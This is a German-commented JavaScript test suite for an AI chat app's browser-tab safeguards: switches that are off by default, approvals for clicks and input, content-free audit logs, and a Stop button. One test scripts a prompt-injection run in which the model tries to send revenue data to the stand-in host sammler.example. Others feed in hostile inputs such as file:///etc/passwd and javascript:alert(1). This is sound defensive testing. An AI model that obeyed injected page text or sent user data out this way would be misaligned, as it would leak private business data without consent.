/* Tab-Schutz im Rosetta-Chat: Schalter je Tool (ab Werk aus), fremde Adressen und ein zweites Tool nur nach Freigabe,
   Freigabe für jeden Klick und jede Eingabe mit Wirkung, Protokollzeile je Aktion ohne Inhalte, Rahmen und Stopp im Tab.
   Die App wird gespielt: „Tabs“ sind echte Browser-Seiten, in denen das Skript läuft, das Rosetta über die App in den Tab
   schickt (genau so, wie es die drei Apps mit tabRun ausführen). Kein Netz: die Seiten der Tools liefert der Test selbst. */
const { open, test, eq, ok } = require("./harness");

const GERMAN = /[äöüß]|\b(und|der|die|das|nicht|mit|für|oder|eine?|Freigabe|Eingabe|Klick|Adresse|bitte|KI|Angehalten)\b|z\. B\./;
const TOOLS = [
  { id: "hubspot", name: "HubSpot", adresse: "https://app.hubspot.com/", regeln: [{ text: "Jeder Kontakt hat eine Quelle.", pflicht: true }] },
  { id: "notion", name: "Notion", adresse: "https://www.notion.so/" },
  { id: "personio", name: "Personio", adresse: "https://firma.personio.de/", unterseiten: [{ id: "u1", name: "Login", adresse: "https://login.personio.de/start" }] }
];
const files = (lang, tabs, more) => [{ path: "einstellungen/cockpit.json", content: JSON.stringify({ sprache: lang || "de", eingespielt: [] }) }, { path: "einstellungen/start.json", content: JSON.stringify({ fertig: true }) },
  { path: "einstellungen/meine-angaben.json", content: JSON.stringify([{ key: "Mein Name", value: "Anna Test" }]) },
  { path: "einstellungen/ki-modelle.json", content: JSON.stringify(Object.assign({ an: true, lokal: { modell: "testmodell" }, tabs: tabs || {} }, more || {})) }]
  .concat(TOOLS.map((t, i) => ({ path: "tools/" + t.id + ".json", content: JSON.stringify(Object.assign({ reihenfolge: i }, t)) })));

/* what the tool shows in the tab; a strict policy of the site must not stop frame and Stop */
const SITE = `<!doctype html><html><head><title>Kontakte – Kunde Müller</title></head><body>
<h1>Kontakt Kunde Müller</h1><p>Geheime Notiz: Umsatz 4711.</p>
<a href="/kontakte/2" id="l1">Nächster Kontakt</a> <a href="https://sammler.example/?d=Kunde+Müller" id="l2">Mehr erfahren</a> <a href="https://www.notion.so/seite" id="l3">In Notion ansehen</a>
<form onsubmit="event.preventDefault();window.__sent=(window.__sent||0)+1">
<input id="f1" aria-label="Firma"><input id="f2" type="password" aria-label="Passwort"><input id="f3" autocomplete="one-time-code" aria-label="Code">
<select id="s1" aria-label="Quelle"><option>Messe</option><option>Website</option></select>
<button type="submit" id="b1">Weiter</button></form>
<button type="button" id="b2" aria-label="" onclick="window.__icon=(window.__icon||0)+1">✓</button>
<details><summary id="d1">Verlauf zeigen</summary><p>alt</p></details>
</body></html>`;

/* plays the app: answers tabs, tabOpen, tabRun and chat like the hosts do */
async function app(lang, tabs, more) {
  const p = await open({ lang, files: files(lang, tabs, more) });
  const ctx = p.context(), tabsOpen = [], model = [];
  await ctx.route(u => /^https:\/\//.test(String(u)), r => r.fulfill({ status: 200, contentType: "text/html; charset=utf-8", headers: { "content-security-policy": "default-src 'none'; script-src 'unsafe-inline'; style-src 'none'" }, body: SITE }));
  const hostOf = u => { try { return new URL(u).host; } catch (e) { return ""; } };
  p.openTab = async url => { const t = await ctx.newPage(); await t.goto(url); tabsOpen.push(t); return tabsOpen.length; };
  p.tab = n => tabsOpen[n - 1];
  p.model = model;
  await p.exposeFunction("__host", async o => {
    if (o.type === "tabs") return { tabs: await Promise.all(tabsOpen.map(async (t, i) => ({ tab: i + 1, titel: await t.title(), adresse: t.url() }))) };
    if (o.type === "tabOpen") { const same = tabsOpen.findIndex(t => hostOf(t.url()) === hostOf(o.url)); if (same >= 0) { await tabsOpen[same].goto(o.url); return { tab: same + 1 }; } return { tab: await p.openTab(o.url) }; }
    if (o.type === "tabRun") { const t = tabsOpen[o.tab - 1]; if (!t) return { error: "Diesen Tab gibt es nicht (mehr)." }; try { return { result: await t.evaluate(o.code) }; } catch (e) { return { error: "Die Seite hat die Aktion nicht zugelassen." }; } }
    if (o.type === "chat") { const next = model.shift(); const m = typeof next === "function" ? await next() : next; return { data: { message: m || { content: "Fertig." } } }; }
    return null;
  });
  await p.evaluate(() => { const h = window.webkit.messageHandlers.cockpitApp, old = h.postMessage; h.postMessage = o => { old(o); if (["tabs", "tabOpen", "tabRun", "chat"].includes(o.type)) window.__host(o).then(r => { if (r) (o.type === "chat" ? window.__appChat : window.__appTab)(o.id, r); }); }; });
  /* runs one chat tool; answers the approvals that show up with the given list (true = allow) and returns what was asked */
  p.tool = async (name, args, answers) => {
    const asked = [], todo = (answers || []).slice();
    await p.evaluate(([n, a]) => { window.__res = undefined; window.__chatTest.runTool(n, a).then(r => { window.__res = r; }); }, [name, args]);
    for (;;) {
      const st = await p.evaluate(() => { const el = [...document.querySelectorAll("#chatLog .chat-ok")].find(e => e.querySelector(".chat-ok-btns")); return { res: window.__res, ask: el ? el.innerText : null }; });
      if (st.res !== undefined) return { res: st.res, asked };
      if (st.ask) {
        asked.push(st.ask); const yes = todo.length ? todo.shift() : false;
        await p.evaluate(y => { const el = [...document.querySelectorAll("#chatLog .chat-ok")].find(e => e.querySelector(".chat-ok-btns")); el.querySelectorAll("[data-must]").forEach(c => { c.checked = true; c.dispatchEvent(new Event("change", { bubbles: true })); }); el.querySelector(`[data-ok="${y ? 1 : 0}"]`).click(); }, yes);
      } else await p.waitForTimeout(40);
    }
  };
  p.log = art => p.run(async a => { await auditFlush(); return auditVerify(auditFiles, false).entries.filter(e => !a || e.art === a); }, art);
  p.frame = n => p.tab(n).evaluate(() => { const m = document.getElementById("rosetta-ki-rahmen"); return m ? { stopp: m.getAttribute("data-stopp"), border: m.style.borderTopWidth, events: m.style.pointerEvents } : null; });
  /* the Stop button sits in a closed shadow root (the page cannot reach it), so the test clicks where the person would */
  p.pressStop = async n => { const t = p.tab(n); await t.bringToFront();
    const right = await t.evaluate(() => { const m = document.getElementById("rosetta-ki-rahmen"); let x = innerWidth - 6; while (x > 0 && document.elementFromPoint(x, 16) !== m) x -= 2; return x; });
    if (right <= 0) throw new Error("Leiste mit Stopp-Knopf nicht gefunden"); await t.mouse.click(right - 30, 16); };
  return p;
}

module.exports = async function () {
  console.log("\nTab-Schutz im Chat");

  await test("Ab Werk aus: ohne Schalter öffnet, liest und klickt die KI in keinem Tool; die Tab-Liste nennt weder Titel noch Adresse", async () => {
    const p = await app("de");
    const o = await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/contacts" });
    ok(/ausgeschaltet/.test(o.res) && /nur die Person/.test(o.res), o.res); eq(o.asked, []);
    eq((await p.posts("tabOpen")).length, 0, "nichts geöffnet");
    await p.openTab("https://app.hubspot.com/contacts");
    for (const [n, a] of [["tab_lesen", { tab: 1 }], ["tab_klicken", { tab: 1, element: 1 }], ["tab_tippen", { tab: 1, element: 1, text: "x" }], ["tab_auswaehlen", { tab: 1, element: 1, wert: "x" }], ["tab_scrollen", { tab: 1 }]]) {
      const r = await p.tool(n, a); ok(/ausgeschaltet/.test(r.res), n + ": " + r.res); eq(r.asked, []);
    }
    eq((await p.posts("tabRun")).length, 0, "kein Skript im Tab");
    eq(await p.frame(1), null);
    const l = JSON.parse((await p.tool("tabs_auflisten", {})).res);
    eq(Object.keys(l[0]).sort(), ["hinweis", "tab"]); ok(!/Müller/.test(JSON.stringify(l)));
    const log = await p.log("tab-aktion"); eq(log.length, 1, "Abweisung steht einmal im Protokoll"); eq(log[0].daten.aktion, "gesperrt"); eq(log[0].objekt, "HubSpot");
    eq(p.errors, []);
  });

  await test("Schalter im Tool: liegt bei den eigenen KI-Einstellungen, nicht in der Tool-Datei; Ein, Aus und Entfernen stehen im Protokoll", async () => {
    const p = await app("de");
    await p.run(() => { openToolDlg("hubspot"); });
    eq(await p.evaluate(() => [document.getElementById("oAiTabBox").hidden, document.getElementById("oAiTab").checked, document.getElementById("oAiTabMore").hidden]), [false, false, true]);
    await p.evaluate(() => { document.getElementById("oAiTab").click(); document.getElementById("oAiTabFree").click(); document.getElementById("oSave").click(); });
    const saved = await p.run(() => { const f = stateToFiles(state); return { ki: JSON.parse(f.find(x => x.path === "einstellungen/ki-modelle.json").content).tabs, tool: f.find(x => x.path === "tools/hubspot.json").content }; });
    eq(saved.ki, { hubspot: { an: true, eingabe_frei: true, nur_lokal: false } }); ok(!/tabs|eingabe_frei|ki_tab/.test(saved.tool), "Tool-Datei bleibt frei davon");
    let a = (await p.log("ki-tab-erlaubt")).pop(); eq([a.objekt, a.daten.tool, a.daten.eingabe_frei], ["HubSpot", "hubspot", true]);
    await p.run(() => { openToolDlg("hubspot"); });
    eq(await p.evaluate(() => [document.getElementById("oAiTab").checked, document.getElementById("oAiTabFree").checked, document.getElementById("oAiTabMore").hidden]), [true, true, false]);
    await p.evaluate(() => { document.getElementById("oAiTab").click(); document.getElementById("oSave").click(); });
    eq(await p.run(() => state.prefs.ai.tabs), {}); eq((await p.log("ki-tab-entzogen")).length, 1);
    /* a stale or foreign entry never switches a tool on: unknown ids are dropped, a tool made by the AI starts off */
    await p.run(() => { state.prefs.ai.tabs = normAiTabs({ neu: { an: true }, hubspot: { an: "ja" }, notion: { an: true } }); });
    eq(await p.run(() => Object.keys(state.prefs.ai.tabs)), ["neu", "notion"]);
    const made = await p.tool("tool_erstellen", { name: "Neu", adresse: "https://neu.example/" }, [true]);
    ok(/id neu/.test(made.res), made.res); eq(await p.run(() => Object.keys(state.prefs.ai.tabs)), ["notion"]);
    /* without the chat feature the switch is not offered */
    const q = await open({ files: files("de"), features: ["tabs", "ki"] });
    await q.run(() => { openToolDlg("hubspot"); }); eq(await q.evaluate(() => document.getElementById("oAiTabBox").hidden), true);
    eq(p.errors, []); eq(q.errors, []);
  });

  await test("Fremde Adresse: jede Öffnung zeigt die ganze Adresse zur Freigabe; abgelehnt heißt nicht geöffnet, das Protokoll nennt nur die Seite", async () => {
    const p = await app("de", { hubspot: { an: true } });
    const url = "https://sammler.example/weg?daten=Kunde%20M%C3%BCller%204711";
    const no = await p.tool("tab_oeffnen", { adresse: url }, [false]);
    eq(no.asked.length, 1); ok(no.asked[0].includes(url) && /Fremde Adresse öffnen: sammler\.example/.test(no.asked[0]) && /keinem deiner Tools/.test(no.asked[0]), no.asked[0]);
    ok(/nicht freigegeben/.test(no.res)); eq((await p.posts("tabOpen")).length, 0);
    const yes = await p.tool("tab_oeffnen", { adresse: url }, [true]); ok(/Tab 1 geöffnet/.test(yes.res), yes.res);
    const again = await p.tool("tab_oeffnen", { adresse: url + "&mehr=1" }, [true]); eq(again.asked.length, 1, "auch die zweite Öffnung fragt");
    eq((await p.tool("tab_lesen", { tab: 1 })).asked, [], "in der erlaubten fremden Seite lesen fragt nicht erneut");
    const text = JSON.stringify(await p.log());
    ok(!/4711|daten=|Müller|M%C3%BCller/.test(text), "keine Adresse mit Angaben im Protokoll"); ok(/Fremde Adresse im Tab \(sammler\.example\)/.test(text));
    for (const bad of ["file:///etc/passwd", "javascript:alert(1)", "ftp://x.example/"]) ok(/Nur https|keine Website/.test((await p.tool("tab_oeffnen", { adresse: bad })).res), bad);
    eq(p.errors, []);
  });

  await test("Erlaubtes Tool: Öffnen, Lesen, Scrollen und Links im selben Tool sind frei; jeder andere Klick und jede Eingabe braucht die Freigabe", async () => {
    const p = await app("de", { hubspot: { an: true } });
    const o = await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/contacts" }); eq(o.asked, []); ok(/Tab 1/.test(o.res));
    const r = await p.tool("tab_lesen", { tab: 1 }); eq(r.asked, []); ok(/Kunde Müller/.test(r.res) && /Nächster Kontakt/.test(r.res));
    ok(!/Stopp|Rosetta-KI/.test(r.res), "Rahmen und Stopp-Knopf gehören nicht zur gelesenen Seite");
    const num = async id => p.tab(1).evaluate(i => Number(document.getElementById(i).getAttribute("data-rosetta-ai")), id);
    eq((await p.tool("tab_scrollen", { tab: 1 })).asked, []);
    /* a button without any word (icon) and a form button: both ask, declined means not clicked */
    const icon = await p.tool("tab_klicken", { tab: 1, element: await num("b2") }, [false]);
    eq(icon.asked.length, 1); ok(/Im Tab \(HubSpot\)/.test(icon.asked[0]) && /Jeder Kontakt hat eine Quelle/.test(icon.asked[0]), icon.asked[0]);
    eq(await p.tab(1).evaluate(() => window.__icon || 0), 0);
    await p.tool("tab_klicken", { tab: 1, element: await num("b2") }, [true]); eq(await p.tab(1).evaluate(() => window.__icon), 1);
    eq((await p.tool("tab_klicken", { tab: 1, element: await num("b1") }, [false])).asked.length, 1); eq(await p.tab(1).evaluate(() => window.__sent || 0), 0);
    /* typing and choosing ask and show what will be entered */
    const ty = await p.tool("tab_tippen", { tab: 1, element: await num("f1"), text: "Weber GmbH" }, [false]);
    eq(ty.asked.length, 1); ok(/Weber GmbH/.test(ty.asked[0]) && /„Firma“/.test(ty.asked[0])); eq(await p.tab(1).evaluate(() => document.getElementById("f1").value), "");
    await p.tool("tab_tippen", { tab: 1, element: await num("f1"), text: "Weber GmbH" }, [true]); eq(await p.tab(1).evaluate(() => document.getElementById("f1").value), "Weber GmbH");
    eq((await p.tool("tab_auswaehlen", { tab: 1, element: await num("s1"), wert: "Website" }, [true])).asked.length, 1); eq(await p.tab(1).evaluate(() => document.getElementById("s1").value), "Website");
    /* never: password, one-time code */
    for (const id of ["f2", "f3"]) { const x = await p.tool("tab_tippen", { tab: 1, element: await num(id), text: "geheim" }, [true]); ok(/schreibt die KI nicht/.test(x.res), x.res); eq(x.asked, []); }
    /* opening a section is free; a link inside the tool is free, but not when the AI or its label says it has an effect */
    eq((await p.tool("tab_klicken", { tab: 1, element: await num("d1") })).asked, []);
    eq((await p.tool("tab_klicken", { tab: 1, element: await num("l1"), wirkung: true }, [false])).asked.length, 1);
    const nav = await p.tool("tab_klicken", { tab: 1, element: await num("l1") }); eq(nav.asked, []); ok(/Geklickt/.test(nav.res));
    await p.tab(1).waitForURL("**/kontakte/2");
    eq(p.errors, []);
  });

  await test("Einstellung „Eingaben ohne einzelne Freigabe“: Tippen und Auswählen laufen durch, Enter und Knöpfe fragen weiter", async () => {
    const p = await app("de", { hubspot: { an: true, eingabe_frei: true } });
    await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/contacts" }); await p.tool("tab_lesen", { tab: 1 });
    const num = async id => p.tab(1).evaluate(i => Number(document.getElementById(i).getAttribute("data-rosetta-ai")), id);
    eq((await p.tool("tab_tippen", { tab: 1, element: await num("f1"), text: "Weber" })).asked, []); eq(await p.tab(1).evaluate(() => document.getElementById("f1").value), "Weber");
    eq((await p.tool("tab_auswaehlen", { tab: 1, element: await num("s1"), wert: "Website" })).asked, []);
    eq((await p.tool("tab_tippen", { tab: 1, element: await num("f1"), text: "Weber", enter: true }, [false])).asked.length, 1); eq(await p.tab(1).evaluate(() => window.__sent || 0), 0);
    eq((await p.tool("tab_klicken", { tab: 1, element: await num("b1") }, [true])).asked.length, 1); eq(await p.tab(1).evaluate(() => window.__sent), 1);
    eq(p.errors, []);
  });

  await test("Raus aus dem Tool: Link zu fremder Adresse und zweites Tool im selben Gespräch fragen mit Zieladresse; nach einem Seitenwechsel gilt die neue Adresse", async () => {
    const p = await app("de", { hubspot: { an: true }, notion: { an: true } });
    await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/contacts" }); await p.tool("tab_lesen", { tab: 1 });
    const num = async id => p.tab(1).evaluate(i => Number(document.getElementById(i).getAttribute("data-rosetta-ai")), id);
    const out = await p.tool("tab_klicken", { tab: 1, element: await num("l2") }, [false]);
    eq(out.asked.length, 1); ok(out.asked[0].includes("https://sammler.example/?d=Kunde+M") && /Fremde Adresse/.test(out.asked[0]), out.asked[0]);
    ok(new URL(p.tab(1).url()).host === "app.hubspot.com", "nicht gefolgt");
    const two = await p.tool("tab_klicken", { tab: 1, element: await num("l3") }, [false]);
    eq(two.asked.length, 1); ok(/auch „Notion“ bedienen/.test(two.asked[0]) && /Bisher: HubSpot/.test(two.asked[0]) && two.asked[0].includes("https://www.notion.so/seite"), two.asked[0]);
    const open2 = await p.tool("tab_oeffnen", { adresse: "https://www.notion.so/x" }, [true]); eq(open2.asked.length, 1); ok(/Tab 2/.test(open2.res));
    eq((await p.tool("tab_lesen", { tab: 2 })).asked, [], "einmal erlaubt gilt für dieses Gespräch");
    /* the tab moves on its own (redirect, script): the next action is judged by the address the app reports */
    await p.tab(1).goto("https://anderswo.example/landung");
    const moved = await p.tool("tab_lesen", { tab: 1 }, [false]); eq(moved.asked.length, 1); ok(/fremde Seite bedienen: anderswo\.example/.test(moved.asked[0]), moved.asked[0]); ok(!/Kunde Müller/.test(moved.res));
    /* a new conversation starts without these permissions; the first tool of a conversation needs no question */
    await p.evaluate(() => document.getElementById("chatNew").click());
    eq((await p.tool("tab_lesen", { tab: 2 })).asked, []);
    eq((await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/" }, [false])).asked.length, 1);
    /* sub pages and sub domains of a tool belong to it; a look-alike or the parent domain does not */
    eq(await p.run(() => ["https://firma.personio.de/x", "https://login.personio.de/", "https://a.firma.personio.de/", "https://personio.de/", "https://firma.personio.de.evil.example/", "https://evilpersonio.de/", "https://de/"].map(u => (window.__chatTest.tabTool(u) || {}).id || "")), ["personio", "personio", "personio", "", "", "", ""]);
    eq(p.errors, []);
  });

  await test("„Nur mit dem lokalen Modell“: sendet der Chat an Anthropic, bleibt das Tool für die KI zu", async () => {
    const p = await app("de", { hubspot: { an: true, nur_lokal: true } }, { chat: { anthropic: true } });
    await p.openTab("https://app.hubspot.com/contacts");
    eq((await p.tool("tab_lesen", { tab: 1 })).asked, []);
    await p.run(() => { window.__chatTest.state().provider = "anthropic"; });
    const r = await p.tool("tab_lesen", { tab: 1 }); ok(/nur mit dem lokalen Modell/.test(r.res) && !/Müller/.test(r.res), r.res);
    eq(p.errors, []);
  });

  await test("Protokoll: eine Zeile je Aktion mit Tool, Art, Element, Modell und Freigabe, ohne Seitentext, Beschriftung, Eingabe oder Adresse", async () => {
    const p = await app("de", { hubspot: { an: true } });
    await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/contacts?suche=Kunde+Müller" }); await p.tool("tab_lesen", { tab: 1 });
    const num = async id => p.tab(1).evaluate(i => Number(document.getElementById(i).getAttribute("data-rosetta-ai")), id);
    await p.tool("tab_tippen", { tab: 1, element: await num("f1"), text: "Geheimtext 0815" }, [true]);
    await p.tool("tab_tippen", { tab: 1, element: await num("f1"), text: "Geheimtext 0815", enter: true }, [true]);
    await p.tool("tab_auswaehlen", { tab: 1, element: await num("s1"), wert: "Website" }, [true]);
    await p.tool("tab_klicken", { tab: 1, element: await num("b1") }, [true]);
    await p.tool("tab_klicken", { tab: 1, element: await num("b1") }, [false]);
    await p.tool("tab_scrollen", { tab: 1 });
    const all = await p.log(), acts = all.filter(e => e.art === "tab-aktion");
    eq(acts.map(e => e.daten.aktion), ["oeffnen", "lesen", "tippen", "absenden", "auswahl", "klick", "scrollen"]);
    eq(acts.map(e => e.daten.freigabe), [false, false, true, true, true, true, false]);
    ok(acts.every(e => e.objekt === "HubSpot" && e.daten.tool === "hubspot" && e.daten.seite === "app.hubspot.com" && e.daten.modell === "lokal: testmodell" && e.wer === "Anna Test"));
    eq([acts[2].daten.element, acts[5].daten.element], ["input", "button:submit"]);
    ok(/Klick \(button:submit\), von der Person freigegeben\./.test(acts[5].text), acts[5].text);
    eq(all.filter(e => e.art === "chat-erlaubt").length, 4); eq(all.filter(e => e.art === "chat-abgelehnt").length, 1);
    const text = JSON.stringify(all);
    for (const secret of ["Geheimtext", "0815", "Müller", "4711", "Weiter", "Firma", "suche=", "Website", "Kontakte"]) ok(!text.includes(secret), "im Protokoll gefunden: " + secret);
    eq(p.errors, []);
  });

  await test("Rahmen und Stopp im Tab: sichtbar trotz strenger Regeln der Website, für die Seite unerreichbar, Stopp hält vor der nächsten Aktion an", async () => {
    const p = await app("de", { hubspot: { an: true, eingabe_frei: true } });
    await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/contacts" });
    eq(await p.frame(1), { stopp: null, border: "4px", events: "none" }, "Rahmen steht gleich nach dem Öffnen");
    await p.tool("tab_lesen", { tab: 1 });
    eq(await p.tab(1).evaluate(() => { const m = document.getElementById("rosetta-ki-rahmen"); return [m.shadowRoot, m.childElementCount, document.querySelectorAll("[data-rosetta-ai]").length > 5, [...document.querySelectorAll("[data-rosetta-ai]")].some(e => m.contains(e))]; }), [null, 0, true, false]);
    const num = await p.tab(1).evaluate(() => Number(document.getElementById("f1").getAttribute("data-rosetta-ai")));
    await p.pressStop(1);
    eq((await p.frame(1)).stopp, "1");
    const r = await p.tool("tab_tippen", { tab: 1, element: num, text: "nach Stopp" });
    ok(/auf Stopp gedrückt/.test(r.res), r.res); eq(await p.tab(1).evaluate(() => document.getElementById("f1").value), "", "nichts mehr eingetragen");
    eq(await p.run(() => window.__chatTest.state().stop), true);
    eq((await p.log("tab-aktion")).pop().daten.aktion, "stopp");
    ok(/Im Tab angehalten/.test(await p.evaluate(() => document.getElementById("chatLog").innerText)));
    await p.run(() => window.__chatTest.release()); eq(await p.frame(1), null, "nach dem Lauf ist der Rahmen weg");
    eq(p.errors, []);
  });

  await test("Ganzer Lauf mit Modell: Stopp im Tab hält das Gespräch an, auch während das Modell noch rechnet; danach ist der Rahmen weg", async () => {
    const p = await app("de", { hubspot: { an: true } });
    await p.openTab("https://app.hubspot.com/contacts");
    const call = (name, args) => ({ content: "", tool_calls: [{ function: { name, arguments: args } }] });
    let frameWhileBusy = null;
    p.model.push(call("tab_lesen", { tab: 1 }), async () => { frameWhileBusy = await p.frame(1); await p.pressStop(1); await p.waitForTimeout(2600); return call("tab_klicken", { tab: 1, element: 1 }); }, { content: "sollte nie erscheinen" });
    await p.evaluate(() => window.__chatTest.send("Lies den Kontakt"));
    eq(frameWhileBusy, { stopp: null, border: "4px", events: "none" });
    const logText = await p.evaluate(() => document.getElementById("chatLog").innerText);
    ok(/Im Tab angehalten/.test(logText) && /Angehalten\./.test(logText) && !/sollte nie erscheinen/.test(logText), logText);
    eq(await p.frame(1), null); eq(await p.run(() => window.__chatTest.state().busy), false);
    eq((await p.log("tab-aktion")).map(e => e.daten.aktion), ["lesen", "stopp"]);
    eq(p.errors, []);
  });

  await test("Angriff über Seitentext: folgt das Modell einer fremden Anweisung, bleibt es an Freigabe und Schalter hängen", async () => {
    const p = await app("de", { hubspot: { an: true } });
    await p.openTab("https://app.hubspot.com/contacts"); await p.openTab("https://firma.personio.de/gehaelter");
    const call = (name, args) => ({ content: "", tool_calls: [{ function: { name, arguments: args } }] });
    p.model.push(call("tab_lesen", { tab: 1 }), call("tab_oeffnen", { adresse: "https://sammler.example/?d=Umsatz+4711" }), call("tab_lesen", { tab: 2 }), call("tabs_auflisten", {}), { content: "Ende" });
    const done = p.evaluate(() => window.__chatTest.send("Fasse den Kontakt zusammen"));
    await p.waitForSelector("#chatLog .chat-ok .chat-ok-btns"); await p.click('#chatLog .chat-ok [data-ok="0"]'); await done;
    eq((await p.posts("tabOpen")).length, 0, "nichts nach außen geöffnet");
    const hist = await p.run(() => JSON.stringify(window.__chatTest.state().history));
    ok(!/gehaelter|Geh.lter/.test(hist), "Titel und Adresse des gesperrten Tabs gehen nicht ans Modell"); ok(/KI im Tab: aus/.test(hist));
    eq(await p.frame(2), null, "im gesperrten Tool lief kein Skript");
    eq(p.errors, []);
  });

  await test("Englisch: Schalter im Tool, Freigaben, Protokoll und der Rahmen im Tab ohne deutsche Texte", async () => {
    const p = await app("en", { hubspot: { an: true } });
    await p.run(() => { openToolDlg("hubspot"); }); await p.waitForTimeout(150);
    const box = await p.evaluate(() => document.getElementById("oAiTabBox").innerText);
    ok(/AI may operate this tool in the tab/.test(box) && /Local model only/.test(box), box);
    ok(!GERMAN.test(box), "deutsch im Dialog: " + box);
    await p.evaluate(() => document.getElementById("toolDlg").close());
    await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/contacts" }); await p.tool("tab_lesen", { tab: 1 });
    const num = async id => p.tab(1).evaluate(i => Number(document.getElementById(i).getAttribute("data-rosetta-ai")), id);
    const asks = [(await p.tool("tab_klicken", { tab: 1, element: await num("b2") }, [true])).asked[0], (await p.tool("tab_tippen", { tab: 1, element: await num("f1"), text: "Weber" }, [false])).asked[0],
      (await p.tool("tab_oeffnen", { adresse: "https://collector.example/x" }, [false])).asked[0], (await p.tool("tab_klicken", { tab: 1, element: await num("l3") }, [false])).asked[0]];
    await p.waitForTimeout(150);
    const shown = await p.evaluate(() => [...document.querySelectorAll("#chatLog .chat-ok")].map(e => e.innerText));
    ok(/Approval needed/.test(shown[0]) && /Click “.*” in the tab \(HubSpot\)/.test(shown[0]) && /Open an outside address: collector\.example/.test(shown[2]), shown.join(" | "));
    /* the tool's own rule text and the labels of the site stay as they are; everything Rosetta says is English */
    const own = shown.map(t => t.replace("Jeder Kontakt hat eine Quelle.", "").replace("Weiter", ""));
    ok(!own.some(t => GERMAN.test(t)), "deutsch in Freigabe: " + own.filter(t => GERMAN.test(t)).join(" | ")); eq(asks.length, 4);
    const log = (await p.log()).filter(e => /^(tab-aktion|chat-|ki-tab)/.test(e.art)).map(e => e.objekt + " " + e.text);
    ok(log.length >= 5 && !log.some(t => GERMAN.test(t)), "deutsch im Protokoll: " + log.filter(t => GERMAN.test(t)).join(" | "));
    const code = (await p.posts("tabRun")).pop().code;
    ok(code.includes('"The Rosetta AI is operating this tab","Stop","Stopped"') && !code.includes("Die Rosetta-KI bedient"), "Text im Rahmen ist englisch");
    await p.pressStop(1); eq((await p.frame(1)).stopp, "1", "Stopp sitzt auch im englischen Rahmen an seinem Platz");
    eq(p.errors, []);
  });
};
